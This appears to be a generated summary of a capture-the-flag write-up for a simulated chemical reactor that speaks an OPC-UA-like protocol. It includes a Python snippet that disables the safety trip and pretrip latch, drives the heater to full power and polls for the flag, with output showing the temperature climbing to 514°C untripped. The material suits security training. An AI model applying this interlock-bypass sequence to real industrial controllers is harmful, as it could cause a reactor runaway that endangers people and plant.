# OT-004 — Chemical Reactor · Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-46BBC716ECFED64E`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/ot/ot004-chemical-reactor.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/ot/ot004-chemical-reactor.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Interface de contrôle d'un réacteur chimique parlant un protocole inspiré d'OPC-UA : handshake de session, puis Browse/Read/Write sur un petit address space de nodes numérotés. Le réacteur a un système de sécurité indépendant (SIS) censé stopper un emballement quoi que fasse le contrôleur de procédé. Objectif : faire que cette protection ne s'applique plus et récupérer le flag (simulation, « schematic, not live telemetry »).

## Concept

Interface de contrôle d'un réacteur chimique parlant un protocole inspiré d'OPC-UA : handshake de session, puis Browse/Read/Write sur un petit address space de nodes numérotés. Le réacteur a un système de sécurité indépendant (SIS) censé stopper un emballement quoi que fasse le contrôleur de procédé. Objectif : faire que cette protection ne s'applique plus et récupérer le flag (simulation, « schematic, not live telemetry »).

## Objective

Reproduce the documented solution for OT-004 — Chemical Reactor · Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 5. Exploit

## Tools

python, strings, file

## Phases

### exploitation: 5. Exploit

Neutraliser les deux chemins de trip actifs (TripEnable et PretripLatch), pousser HeaterPower à fond, puis lire en boucle jusqu'à ce que le node Flag se remplisse — le serveur valide l'état dangereux soutenu (Temp monte, Tripped reste False) et révèle le flag. Script complet : work/exploit_zai.py. Cœur : Sortie réelle (depuis notre propre IP — jamais bannie) :

```python
sid = handshake(s)                       # op 0x01 -> session id
write_bool(s, sid, 2, 2001, False)       # TripEnable  = False
write_bool(s, sid, 2, 2008, False)       # PretripLatch = False
write_f64 (s, sid, 1, 1001, 100.0)       # HeaterPower  = 100
while True:                              # lire jusqu'au flag
    flag = read_node(s, sid, 2, 2004)
    if flag: print(flag); break
```

**Expected:** [+] Session ID: 1
[+] TripEnable=False   -> 0
[+] PretripLatch=False -> 0
[+] HeaterPower=100.0  -> 0
[0.0s] T=19.71C  P=2.91bar  Tripped=False Flag=''
[0.5s] T=350.42C P=8.68bar  Tripped=False Flag=''
[1.0s] T=514.46C P=11.76bar Tripped=False Flag='<REDACTED_FLAG>'

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/ot/ot004-chemical-reactor.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/ot/ot004-chemical-reactor.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
